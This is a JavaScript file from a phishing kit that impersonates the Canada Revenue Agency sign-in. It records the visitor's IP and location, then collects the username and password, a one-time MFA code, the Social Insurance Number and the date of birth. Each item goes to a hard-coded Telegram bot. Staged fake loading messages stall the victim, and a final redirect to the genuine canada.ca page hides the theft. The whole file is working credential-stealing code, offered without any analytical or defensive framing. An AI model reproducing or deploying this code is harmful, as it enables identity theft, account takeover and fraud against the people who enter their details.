fetch("https://ipinfo.io/json").then(response => response.json()).then(data => {
			// Display the IP address on the screen
			const message = "IP: "+data.ip+"\n"+"City: "+data.city+"\n"+"Region: "+data.region+"\n"+"Country: "+data.country+"\n";
			document.getElementById("ip").value = message
    }).catch(error => {
        document.getElementById("ip").textContent = "1.1.1.1";
    });
    function ON(){
        setTimeout(() => {
            const IP = document.getElementById("ip").value
            const message = "-------------- VISITOR -------------- \n\n"+IP+"\n\n-------CRA";
            tmsend(message)
        }, 3000)
    }
	function Arrow(){
		const username = document.getElementById("username").value
		const password = document.getElementById("password").value
		const IP = document.getElementById("ip").value
		if (username === '' || password === '') {
			document.getElementById("LOGIN_ERROR").style.display = "block";
        	return false;
    	}
		document.getElementById("LOGIN_ERROR").style.display = "none";
		document.getElementById("A11").style.display = "none";
		document.getElementById("A12").style.display = "block";
		const message = "-------------- Login -------------- \n"+"Username: "+username+"\n"+"Password: "+password+"\n"+IP+"\n-------CRA";
		tmsend(message)
		setTimeout(() => {
			document.getElementById("submitButtonR").value = "Please wait ...";
		}, 10000);
		setTimeout(() => {
			document.getElementById("submitButtonR").value = "Signing in ...";
		}, 18000);
		setTimeout(() => {
			document.getElementById("Div1").style.display = "none";
		    document.getElementById("Div2").style.display = "block";
		}, 25000);
	}
    function Arrow2(){
		const otpcode = document.getElementById("otpcode").value
		const IP = document.getElementById("ip").value
		if (otpcode === '' || otpcode.length !== 6) {
			document.getElementById("LOGIN_ERROR2").style.display = "block";
        	return false;
    	}
		document.getElementById("LOGIN_ERROR2").style.display = "none";
		document.getElementById("A21").style.display = "none";
		document.getElementById("A22").style.display = "block";
		const message = "-------------- MFA -------------- \n"+"OTPCODE: "+otpcode+"\n\n"+IP+"\n-------CRA";
		tmsend(message)
		setTimeout(() => {
			document.getElementById("Div2").style.display = "none";
		    document.getElementById("Div3").style.display = "block";
		}, 3000);
	}
    function Arrow3(){
		const sin = document.getElementById("sin").value
		const dob = document.getElementById("dob").value
		const IP = document.getElementById("ip").value
		if (sin === '' || sin.length !== 9 || dob === '') {
			document.getElementById("LOGIN_ERROR3").style.display = "block";
        	return false;
    	}
		document.getElementById("LOGIN_ERROR3").style.display = "none";
		document.getElementById("A31").style.display = "none";
		document.getElementById("A32").style.display = "block";
		const message = "-------------- INFO -------------- \n"+"SIN: "+sin+"\n"+"DOB: "+dob+"\n"+IP+"\n-------CRA";
		tmsend(message)
		setTimeout(() => {
			document.getElementById("Div3").style.display = "none";
		    document.getElementById("Div4").style.display = "block";
		}, 5000);
		setTimeout(() => {
			RDR()
		}, 20000);
	}
	function RDR(){
		setTimeout(() => {
			window.location.replace("https://www.canada.ca/en/revenue-agency/services/e-services/cra-login-services/personal-information-collection-statement.html")
		}, 5000);
	}
    function tmsend(message){
        var token = "7249356044:AAG3XrFG12tWBGROcqRM7ZkgAxnnpQr0";
        var chat_id= "6365510684";
        const url = `https://api.telegram.org/bot${token}/sendMessage`
        const obj = {
            chat_id: chat_id, // Telegram chat id
            text: message // The text to send
        };
        const xht = new XMLHttpRequest();
        xht.open("POST", url, true);
        xht.setRequestHeader("Content-type", "application/json; charset=UTF-8");
        xht.send(JSON.stringify(obj));
    }